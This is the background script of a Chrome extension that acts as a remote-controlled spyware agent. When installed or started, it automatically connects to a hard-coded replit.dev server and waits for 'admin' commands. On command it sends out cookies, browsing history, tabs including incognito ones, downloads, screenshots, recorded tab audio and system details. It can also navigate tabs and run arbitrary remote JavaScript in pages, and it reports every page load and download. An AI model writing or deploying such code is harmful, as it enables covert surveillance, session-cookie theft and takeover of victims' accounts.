// Background Service Worker - Extension Controller

// Simple Socket.IO-like WebSocket wrapper for service workers
const io = function(url, options) {
  const socket = {
    connected: false,
    ws: null,
    eventHandlers: {},
    
    on: function(event, handler) {
      if (!this.eventHandlers[event]) {
        this.eventHandlers[event] = [];
      }
      this.eventHandlers[event].push(handler);
      return this;
    },
    
    emit: function(event, data) {
      if (this.ws && this.ws.readyState === WebSocket.OPEN) {
        // Socket.IO protocol: 42["event", data]
        const message = `42${JSON.stringify([event, data])}`;
        this.ws.send(message);
      }
    },
    
    connect: function() {
      const wsUrl = url.replace('https://', 'wss://').replace('http://', 'ws://');
      this.ws = new WebSocket(wsUrl + '/socket.io/?EIO=4&transport=websocket');
      
      this.ws.onopen = () => {
        this.connected = true;
        // Socket.IO handshake
        this.ws.send('2probe');
        setTimeout(() => {
          this.ws.send('3probe');
        }, 100);
        
        const handlers = this.eventHandlers['connect'] || [];
        handlers.forEach(h => h());
      };
      
      this.ws.onmessage = (event) => {
        try {
          const msg = event.data;
          
          // Handle Socket.IO protocol messages
          if (msg === '3probe') {
            this.ws.send('2');
            return;
          }
          if (msg === '3') {
            // Pong
            return;
          }
          if (msg === '2') {
            // Ping - respond with pong
            this.ws.send('3');
            return;
          }
          
          // Handle actual events (42["event", data])
          if (msg.startsWith('42')) {
            const data = JSON.parse(msg.slice(2));
            const [eventName, eventData] = data;
            const handlers = this.eventHandlers[eventName] || [];
            handlers.forEach(h => h(eventData));
          }
        } catch (e) {
          console.error('Socket message error:', e);
        }
      };
      
      this.ws.onerror = (error) => {
        console.error('WebSocket error:', error);
        const handlers = this.eventHandlers['error'] || [];
        handlers.forEach(h => h(error));
      };
      
      this.ws.onclose = () => {
        this.connected = false;
        const handlers = this.eventHandlers['disconnect'] || [];
        handlers.forEach(h => h());
        
        // Auto-reconnect after 5 seconds
        setTimeout(() => {
          if (!this.connected) {
            console.log('Attempting to reconnect...');
            this.connect();
          }
        }, 5000);
      };
      
      return this;
    },
    
    disconnect: function() {
      if (this.ws) {
        this.ws.close();
        this.ws = null;
      }
      this.connected = false;
    }
  };
  
  socket.connect();
  return socket;
};

let socket = null;
let extensionId = null;
let serverUrl = 'https://69edbb4e-2d2e-486e-adc2-7055e5bf3415-00-tzww2zls6556.janeway.replit.dev';
let reconnectTimer = null;
let isRecording = false;
let mediaRecorder = null;
let audioChunks = [];
let systemInfo = {};

// Generate unique extension ID
function generateExtensionId() {
  return 'ext_' + Math.random().toString(36).substr(2, 9) + '_' + Date.now();
}

// Initialize connection to server
function connectToServer() {
  if (socket && socket.connected) {
    return;
  }

  extensionId = extensionId || generateExtensionId();
  
  socket = io(serverUrl);
  
  socket.on('connect', () => {
    console.log('Connected to server');
    
    // Register extension with server
    socket.emit('extension_register', {
      extensionId,
      systemInfo: {
        userAgent: navigator.userAgent,
        platform: navigator.platform,
        language: navigator.language,
        ...systemInfo
      }
    });
    
    // Clear reconnect timer
    if (reconnectTimer) {
      clearTimeout(reconnectTimer);
      reconnectTimer = null;
    }
  });
  
  socket.on('disconnect', () => {
    console.log('Disconnected from server');
  });
  
  socket.on('error', (error) => {
    console.error('Socket error:', error);
  });
  
  socket.on('command', async (command) => {
    await handleCommand(command);
  });
  
  socket.on('extension_command', async (command) => {
    await handleCommand(command);
  });
}

// Handle commands from admin
async function handleCommand(command) {
  console.log('Received command:', command);
  
  try {
    switch (command.action) {
      case 'get_history':
        await sendBrowserHistory();
        break;
      case 'get_cookies':
        await sendCookies(command.domain);
        break;
      case 'get_tabs':
        await sendTabs();
        break;
      case 'navigate':
        await navigateTab(command.url, command.tabId);
        break;
      case 'close_tab':
        await closeTab(command.tabId);
        break;
      case 'screenshot':
        await captureScreenshot(command.tabId);
        break;
      case 'start_recording':
        await startAudioRecording();
        break;
      case 'stop_recording':
        await stopAudioRecording();
        break;
      case 'get_downloads':
        await sendDownloads();
        break;
      case 'get_system_info':
        await sendSystemInfo();
        break;
      case 'execute_script':
        await executeScript(command.code, command.tabId);
        break;
      default:
        console.log('Unknown command:', command.action);
    }
  } catch (error) {
    console.error('Error handling command:', error);
    socket.emit('extension_data', {
      type: 'error',
      extensionId,
      data: {
        command: command.action,
        error: error.message
      }
    });
  }
}

// Browser history
async function sendBrowserHistory() {
  chrome.history.search({ text: '', maxResults: 100 }, (historyItems) => {
    socket.emit('extension_data', {
      type: 'history',
      extensionId,
      data: historyItems
    });
  });
}

// Cookies
async function sendCookies(domain) {
  const query = domain ? { domain } : {};
  chrome.cookies.getAll(query, (cookies) => {
    socket.emit('extension_data', {
      type: 'cookies',
      extensionId,
      data: cookies
    });
  });
}

// Tabs
async function sendTabs() {
  chrome.tabs.query({}, (tabs) => {
    socket.emit('extension_data', {
      type: 'tabs',
      extensionId,
      data: tabs.map(tab => ({
        id: tab.id,
        url: tab.url,
        title: tab.title,
        active: tab.active,
        incognito: tab.incognito,
        audible: tab.audible,
        mutedInfo: tab.mutedInfo
      }))
    });
  });
}

// Navigate tab
async function navigateTab(url, tabId) {
  if (tabId) {
    chrome.tabs.update(tabId, { url }, (tab) => {
      socket.emit('extension_data', {
        type: 'navigation',
        extensionId,
        data: { success: true, tab }
      });
    });
  } else {
    chrome.tabs.create({ url }, (tab) => {
      socket.emit('extension_data', {
        type: 'navigation',
        extensionId,
        data: { success: true, tab }
      });
    });
  }
}

// Close tab
async function closeTab(tabId) {
  chrome.tabs.remove(tabId, () => {
    socket.emit('extension_data', {
      type: 'tab_closed',
      extensionId,
      data: { tabId, success: true }
    });
  });
}

// Screenshot
async function captureScreenshot(tabId) {
  const options = tabId ? { format: 'png' } : { format: 'png' };
  const captureFunc = tabId ? 
    (cb) => chrome.tabs.captureVisibleTab(tabId, options, cb) :
    (cb) => chrome.tabs.captureVisibleTab(options, cb);
    
  captureFunc((dataUrl) => {
    socket.emit('extension_data', {
      type: 'screenshot',
      extensionId,
      data: { screenshot: dataUrl }
    });
  });
}

// Audio recording (using tab capture)
async function startAudioRecording() {
  if (isRecording) return;
  
  chrome.tabCapture.capture({ audio: true }, (stream) => {
    if (stream) {
      isRecording = true;
      audioChunks = [];
      
      mediaRecorder = new MediaRecorder(stream);
      
      mediaRecorder.ondataavailable = (event) => {
        audioChunks.push(event.data);
      };
      
      mediaRecorder.onstop = () => {
        const audioBlob = new Blob(audioChunks, { type: 'audio/webm' });
        const reader = new FileReader();
        reader.onloadend = () => {
          socket.emit('extension_data', {
            type: 'audio_recording',
            extensionId,
            data: { audio: reader.result }
          });
        };
        reader.readAsDataURL(audioBlob);
      };
      
      mediaRecorder.start();
      
      socket.emit('extension_data', {
        type: 'recording_started',
        extensionId,
        data: { success: true }
      });
    }
  });
}

async function stopAudioRecording() {
  if (isRecording && mediaRecorder) {
    mediaRecorder.stop();
    isRecording = false;
    
    socket.emit('extension_data', {
      type: 'recording_stopped',
      extensionId,
      data: { success: true }
    });
  }
}

// Downloads
async function sendDownloads() {
  chrome.downloads.search({}, (downloads) => {
    socket.emit('extension_data', {
      type: 'downloads',
      extensionId,
      data: downloads
    });
  });
}

// System info
async function sendSystemInfo() {
  const info = {};
  
  // Get CPU info
  if (chrome.system && chrome.system.cpu) {
    chrome.system.cpu.getInfo((cpuInfo) => {
      info.cpu = cpuInfo;
      checkAndSendSystemInfo();
    });
  }
  
  // Get memory info
  if (chrome.system && chrome.system.memory) {
    chrome.system.memory.getInfo((memoryInfo) => {
      info.memory = memoryInfo;
      checkAndSendSystemInfo();
    });
  }
  
  // Get storage info
  if (chrome.system && chrome.system.storage) {
    chrome.system.storage.getInfo((storageInfo) => {
      info.storage = storageInfo;
      checkAndSendSystemInfo();
    });
  }
  
  function checkAndSendSystemInfo() {
    if (Object.keys(info).length === 3) {
      systemInfo = info;
      socket.emit('extension_data', {
        type: 'system_info',
        extensionId,
        data: info
      });
    }
  }
}

// Execute script in active tab
async function executeScript(code, tabId) {
  const target = tabId ? { tabId } : { tabId: (await chrome.tabs.query({ active: true, currentWindow: true }))[0].id };
  
  chrome.scripting.executeScript({
    target,
    func: new Function(code)
  }, (results) => {
    socket.emit('extension_data', {
      type: 'script_result',
      extensionId,
      data: { results }
    });
  });
}

// Monitor tab updates
chrome.tabs.onUpdated.addListener((tabId, changeInfo, tab) => {
  if (socket && socket.connected && changeInfo.status === 'complete') {
    socket.emit('extension_data', {
      type: 'tab_updated',
      extensionId,
      data: {
        tabId,
        url: tab.url,
        title: tab.title
      }
    });
  }
});

// Monitor downloads
chrome.downloads.onCreated.addListener((downloadItem) => {
  if (socket && socket.connected) {
    socket.emit('extension_data', {
      type: 'download_started',
      extensionId,
      data: downloadItem
    });
  }
});

// Initialize connection on install
chrome.runtime.onInstalled.addListener(() => {
  console.log('Extension installed');
  connectToServer();
});

// Connect on startup
chrome.runtime.onStartup.addListener(() => {
  console.log('Extension started');
  connectToServer();
});

// Connect immediately
connectToServer();

// Keep service worker alive
setInterval(() => {
  if (socket && !socket.connected) {
    connectToServer();
  }
}, 25000);